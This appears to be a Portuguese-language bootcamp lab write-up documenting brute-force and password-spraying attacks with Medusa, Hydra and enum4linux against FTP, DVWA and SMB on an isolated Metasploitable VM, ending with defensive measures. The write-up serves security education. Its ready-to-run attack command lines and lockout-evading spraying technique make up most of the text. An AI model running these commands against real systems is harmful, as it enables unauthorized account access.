# Ataque de Brute Force de Senhas com Medusa e Kali Linux

Desafio prático do Bootcamp Santander Cibersegurança da DIO.

> **Aviso:** laboratório realizado em ambiente controlado e isolado no VirtualBox, com máquinas virtuais próprias para estudo. 

## Objetivo

Executar e documentar ataques simulados de força bruta e password spraying em serviços de uma máquina vulnerável de laboratório, compreendendo como credenciais fracas podem ser comprometidas e quais medidas de defesa reduzem esse risco.

Os cenários executados foram:

1. Força bruta no serviço FTP;
2. Automação de tentativas em formulário web do DVWA;
3. Password spraying no SMB, com enumeração de usuários.

## Ambiente do laboratório

| Item | Descrição |
| --- | --- |
| Máquina atacante | Kali Linux em máquina virtual |
| Máquina alvo | Metasploitable em máquina virtual |
| Virtualizador | VirtualBox |
| Rede | Rede interna/host-only do VirtualBox |
| IP do alvo | 192.168.56.101 |
| Serviços testados | FTP, HTTP/DVWA e SMB |
| Ferramenta principal | Medusa |

## 1. Preparação e reconhecimento do alvo

As máquinas Kali Linux e Metasploitable foram iniciadas no VirtualBox, conectadas à mesma rede de laboratório. Em seguida, foi confirmada a comunicação com a máquina alvo e identificados os serviços utilizados nos testes.

```bash
ping -c 4 192.168.56.101
nmap -sV -p 21,80,139,445 192.168.56.101
```
<img width="529" height="195" alt="01-ping" src="https://github.com/user-attachments/assets/fc89e183-1806-4dcf-9521-eeca0cd43a51" />

O teste retornou 4 pacotes transmitidos e 4 recebidos, com 0% de perda, confirmando a comunicação entre o Kali Linux e o Metasploitable.

<img width="766" height="270" alt="02-nmap" src="https://github.com/user-attachments/assets/039cd190-1696-4743-a6ba-ce9c9ab4fe9a" />

Serviços identificados no alvo:

| Porta | Serviço | Versão identificada |
| --- | --- | --- |
| 21/tcp | FTP | vsftpd 2.3.4 |
| 80/tcp | HTTP | Apache httpd 2.2.8 (Ubuntu) DAV/2 |
| 139/tcp | NetBIOS-SSN | Samba smbd 3.X - 4.X (WORKGROUP) |
| 445/tcp | Microsoft-DS/SMB | Samba smbd 3.X - 4.X (WORKGROUP) |

## 2. Wordlists utilizadas

Foram utilizadas listas de usuários e senhas para simular as tentativas de autenticação nos serviços testados.

Foram criadas duas listas pequenas e controladas para o laboratório: `usuarios.txt`, com usuários comuns de ambientes de teste, e `senhas.txt`, com senhas fracas e previsíveis. O objetivo foi simular o comportamento de um ataque automatizado sem utilizar listas extensas.

```bash
mkdir -p ~/lab-dio && cd ~/lab-dio
cat > usuarios.txt <<'EOF'
admin
msfadmin
user
postgres
service
tomcat
root
EOF
cat > senhas.txt <<'EOF'
password
msfadmin
user
postgres
service
tomcat
123456
admin
letmein
qwerty
EOF
```

<img width="468" height="545" alt="03-wordlists" src="https://github.com/user-attachments/assets/5b955d4c-eaa3-4aa6-b4e3-b6b5c820a9b0" />
<img width="185" height="196" alt="03b-senhas" src="https://github.com/user-attachments/assets/35d46cda-fd70-48b0-bcb8-55a26822922f" />

## 3. Força bruta no FTP com Medusa

Com as wordlists criadas, o Medusa foi executado contra o serviço FTP do Metasploitable, testando as combinações de usuários e senhas das listas:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 4 -f -O resultado-ftp.txt
```

- `-h` — IP da máquina alvo;
- `-U` — arquivo com a lista de usuários;
- `-P` — arquivo com a lista de senhas;
- `-M ftp` — módulo do serviço FTP;
- `-t 4` — número de tentativas simultâneas (threads);
- `-f` — encerra o teste ao encontrar a primeira credencial válida;
- `-O resultado-ftp.txt` — salva o resultado em arquivo.

<img width="1285" height="322" alt="04-ftp-sucesso" src="https://github.com/user-attachments/assets/44401f3f-0539-4156-90b4-1fb9d75998bb" />

### Resultado

O Medusa encontrou uma credencial válida no serviço FTP: usuário `msfadmin` com a senha `msfadmin`, indicada pela linha `ACCOUNT FOUND ... [SUCCESS]`. O resultado demonstra o risco de utilizar senhas iguais ao nome do usuário ou credenciais padrão/fáceis de adivinhar.

## 4. Automação de tentativas no formulário web do DVWA

Antes da automação, o formulário de login do DVWA foi inspecionado para identificar o método de envio e os nomes dos campos:

```bash
curl -s http://192.168.56.101/dvwa/login.php | grep -i -E "form|input|user_token"
```

O formulário utiliza o método `POST` para `login.php`, com os campos `username`, `password` e o botão `Login`.

<img width="682" height="223" alt="05-dvwa-formulario" src="https://github.com/user-attachments/assets/c9e2327f-cf74-433e-9061-b8008c232379" />

Também foi confirmado que uma tentativa com senha incorreta retorna a mensagem `Login failed`, utilizada como sinal de falha (`DENY-SIGNAL`) na automação. Em um teste inicial com senha incorreta, o módulo `web-form` do Medusa retornou erro HTTP 302, pois o DVWA redireciona a resposta do login; por isso, a automação do formulário foi validada com uma ferramenta que trata esse comportamento.

```bash
hydra -L usuarios.txt -P senhas.txt -t 4 -f -o resultado-dvwa.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

- `-L` e `-P` — listas de usuários e senhas;
- `-t 4` — tentativas simultâneas;
- `-f` — encerra ao encontrar a primeira credencial válida;
- `-o resultado-dvwa.txt` — salva o resultado em arquivo;
- `http-post-form` — módulo para formulários web via POST;
- `^USER^` e `^PASS^` — posições onde cada usuário e senha são inseridos;
- `F=Login failed` — mensagem que indica falha de autenticação.

<img width="1357" height="227" alt="10-dvwa-sucesso" src="https://github.com/user-attachments/assets/e953af50-d97c-436a-bbd0-e007ecb99a5c" />

### Resultado

A automação encontrou uma credencial válida no DVWA: usuário `admin` com a senha `password`, indicada pela linha `[80][http-post-form] host: 192.168.56.101 login: admin password: password` e pelo resumo `1 valid password found`. O resultado demonstra o risco de manter credenciais padrão ou senhas comuns em aplicações web.

## 5. Password spraying no SMB com enumeração de usuários

Primeiro, os usuários do serviço SMB foram enumerados com o enum4linux:

```bash
enum4linux -U 192.168.56.101 | tee enum-smb.txt
```

A enumeração retornou diversas contas do sistema e também usuários relevantes para o teste, como `msfadmin`, `user`, `postgres`, `service` e `tomcat55`.

<img width="440" height="547" alt="11-smb-enumeracao" src="https://github.com/user-attachments/assets/3b4cf92b-03aa-4198-8b7f-5028263c3cbb" />

Em seguida, foi executado o password spraying: uma única senha (`msfadmin`) testada contra vários usuários enumerados, em vez de muitas senhas contra um único usuário. Essa técnica reduz o número de falhas por conta e, em ambientes reais, pode evitar bloqueios por tentativas repetidas.

```bash
cat > usuarios-smb.txt <<'EOF'
msfadmin
user
postgres
service
tomcat55
EOF
medusa -h 192.168.56.101 -U usuarios-smb.txt -p msfadmin -M smbnt -t 2 -f -O resultado-smb.txt
```

- `-U usuarios-smb.txt` — usuários obtidos na enumeração;
- `-p msfadmin` — uma única senha testada contra todos os usuários (password spraying);
- `-M smbnt` — módulo do serviço SMB;
- `-t 2` — tentativas simultâneas;
- `-f` — encerra ao encontrar a primeira credencial válida;
- `-O resultado-smb.txt` — salva o resultado em arquivo.

### Resultado

O password spraying encontrou uma credencial válida no SMB: usuário `msfadmin` com a senha `msfadmin`, indicada pela linha `ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`. Além de confirmar a credencial, o resultado mostra acesso permitido ao compartilhamento administrativo `ADMIN$`, reforçando o impacto de senhas fracas em serviços de compartilhamento.

<img width="1137" height="176" alt="12-smb-sucesso" src="https://github.com/user-attachments/assets/22a70cfe-252f-4c2f-9549-cc118b9db958" />


## 6. Análise e medidas de defesa

O laboratório demonstra que senhas fracas, previsíveis ou reutilizadas podem ser descobertas por tentativas automatizadas. Entre as medidas que reduzem esse risco estão:

- utilizar senhas longas, únicas e geradas aleatoriamente;
- ativar autenticação em dois fatores (2FA/MFA);
- limitar tentativas de login e bloquear temporariamente contas após falhas repetidas;
- desativar serviços desnecessários e manter os sistemas atualizados;
- monitorar registros de autenticação em busca de tentativas suspeitas;
- utilizar ferramentas de proteção como fail2ban, quando aplicável;
- restringir o acesso a serviços como FTP e SMB somente a redes e usuários autorizados.

## Conclusão

Nos três cenários executados, credenciais fracas ou padrão foram encontradas: `msfadmin/msfadmin` no FTP, `admin/password` no DVWA e `msfadmin/msfadmin` no SMB, neste último com acesso ao compartilhamento `ADMIN$`. O laboratório evidencia que senhas previsíveis, iguais ao nome do usuário ou mantidas como padrão facilitam ataques automatizados de força bruta e password spraying. Também ficou evidente a importância de validar o comportamento de cada serviço antes da automação: no DVWA, o redirecionamento HTTP 302 exigiu ajuste da ferramenta utilizada para o formulário web. Como defesa, devem ser adotadas senhas fortes e únicas, autenticação multifator, limitação de tentativas, monitoramento de autenticações e restrição de serviços expostos.

## Referências

- DIO — Bootcamp Santander Cibersegurança
- Documentação oficial do Kali Linux
- Documentação oficial do Medusa
- Documentação do Metasploitable e do DVWA
